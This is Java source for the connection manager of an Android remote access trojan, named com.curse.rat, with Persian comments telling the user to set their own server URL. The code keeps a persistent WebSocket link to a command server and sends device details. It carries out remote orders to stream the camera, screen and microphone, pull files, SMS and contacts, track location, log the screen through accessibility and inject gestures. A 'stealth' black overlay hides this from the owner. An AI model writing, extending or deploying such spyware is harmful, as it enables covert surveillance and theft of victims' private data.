package com.curse.rat;

import android.content.Context;
import android.os.Build;
import android.util.Log;
import org.json.JSONObject;
import java.net.URI;
import java.util.concurrent.LinkedBlockingQueue;
import io.socket.client.IO;
import io.socket.client.Socket;
import io.socket.emitter.Emitter;

public class ConnectionManager {
    private static final String TAG = "ConnectionManager";
    
    // ⚠️ این آدرس رو بعد از دیپلوی روی Render اینجا بذار (با wss://)
    // مثال: "wss://your-app-name.onrender.com"
    public static String SERVER_URL = "wss://YOUR-APP-NAME.onrender.com";
    
    private static Socket socket;
    private static final LinkedBlockingQueue<String> sendQueue = new LinkedBlockingQueue<String>();
    private static boolean isRunning = false;

    public static void startAsync(final Context context) {
        if (isRunning) return;
        isRunning = true;
        
        // نخ ارسال پیام‌ها
        new Thread(new Runnable() {
            @Override
            public void run() {
                while (true) {
                    try {
                        String data = sendQueue.take();
                        if (socket != null && socket.connected()) {
                            socket.emit("message", data);
                        }
                    } catch (Exception e) {
                        Log.e(TAG, "Sender thread error: " + e.getMessage());
                    }
                }
            }
        }).start();

        connect(context);
    }

    private static void connect(final Context context) {
        try {
            IO.Options opts = new IO.Options();
            opts.transports = new String[]{"websocket"}; // اجبار به WebSocket
            opts.reconnection = true;
            opts.reconnectionAttempts = Integer.MAX_VALUE;
            opts.reconnectionDelay = 5000;
            opts.timeout = 20000;
            // هماهنگ با تنظیمات سرور
            opts.pingInterval = 10000;
            opts.pingTimeout = 30000;
            
            socket = IO.socket(URI.create(SERVER_URL), opts);
            
            socket.on(Socket.EVENT_CONNECT, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    Log.d(TAG, "Connected via WebSocket!");
                    try {
                        sendInitialData(context);
                    } catch (Exception e) {
                        Log.e(TAG, "Initial data error: " + e.getMessage());
                    }
                }
            });
            
            socket.on("message", new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    if (args.length > 0 && args[0] instanceof String) {
                        handleCommand(context, (String) args[0]);
                    }
                }
            });
            
            socket.on(Socket.EVENT_DISCONNECT, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    Log.d(TAG, "Disconnected from server");
                    cleanupManagers();
                }
            });
            
            socket.on(Socket.EVENT_CONNECT_ERROR, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    Log.e(TAG, "Connection error: " + (args.length > 0 ? args[0].toString() : "unknown"));
                }
            });
            
            socket.connect();
            
        } catch (Exception e) {
            Log.e(TAG, "Socket init error: " + e.getMessage());
        }
    }

    private static void cleanupManagers() {
        CameraManager.stopStreaming();
        ScreenManager.stopStreaming();
        if (KeylogManager.getInstance() != null) {
            KeylogManager.getInstance().stopScreenReader();
        }
    }

    private static void sendInitialData(Context context) throws Exception {
        JSONObject jo = new JSONObject();
        jo.put("type", "login");
        jo.put("model", Build.MODEL);
        jo.put("man", Build.MANUFACTURER);
        jo.put("release", Build.VERSION.RELEASE);
        send(jo.toString());
    }

    public static void send(String data) {
        sendQueue.offer(data);
    }

    // ========== این بخش رو دقیقاً از کد قبلی خودت کپی کن ==========
    private static void handleCommand(Context context, String data) {
        try {
            JSONObject jo = new JSONObject(data);
            String order = jo.getString("order");
            Log.d(TAG, "Received order: " + order);

            if (order.equals("camera")) {
                CameraManager.startStreaming(context, jo);
            } else if (order.equals("stop_camera")) {
                CameraManager.stopStreaming();
            } else if (order.equals("file_manager")) {
                FileManager.walk(jo.getString("path"));
            } else if (order.equals("file_download")) {
                FileManager.download(jo.getString("path"));
            } else if (order.equals("sms")) {
                SMSManager.getSMSList(context);
            } else if (order.equals("contacts")) {
                ContactsManager.getContacts(context);
            } else if (order.equals("mic")) {
                MicManager.handle(jo);
            } else if (order.equals("location")) {
                LocManager.getLocation(context);
            } else if (order.equals("device_info")) {
                DeviceInfoManager.getInfo(context);
            } else if (order.equals("screen_reader")) {
                if (KeylogManager.getInstance() != null) {
                    if (jo.getString("action").equals("start")) {
                        KeylogManager.getInstance().startScreenReader();
                    } else {
                        KeylogManager.getInstance().stopScreenReader();
                    }
                }
            } else if (order.equals("screen_share")) {
                if (jo.getString("action").equals("start")) {
                    if (MainActivity.getInstance() != null) {
                        MainActivity.getInstance().requestScreenShare();
                    }
                } else {
                    ScreenManager.stopStreaming();
                }
            } else if (order.equals("automation")) {
                if (KeylogManager.getInstance() != null) {
                    KeylogManager.getInstance().processCommand(jo.getString("command"), jo.getString("argument"));
                }
            } else if (order.equals("stealth")) {
                if (KeylogManager.getInstance() != null) {
                    KeylogManager.getInstance().toggleBlackOverlay(jo.getBoolean("enable"));
                }
            } else if (order.equals("gesture")) {
                if (KeylogManager.getInstance() != null) {
                    String type = jo.getString("type");
                    Log.d(TAG, "Executing gesture: " + type);
                    if (type.equals("click")) {
                        KeylogManager.getInstance().click(jo.getInt("x"), jo.getInt("y"));
                    } else if (type.equals("swipe")) {
                        KeylogManager.getInstance().swipe(jo.getInt("x1"), jo.getInt("y1"), jo.getInt("x2"), jo.getInt("y2"), jo.getInt("duration"));
                    } else if (type.equals("action")) {
                        KeylogManager.getInstance().performAction(jo.getInt("actionId"));
                    }
                } else {
                    Log.w(TAG, "Gesture received but KeylogManager (Accessibility) is NOT active!");
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Command handling error: " + e.getMessage());
        }
    }
}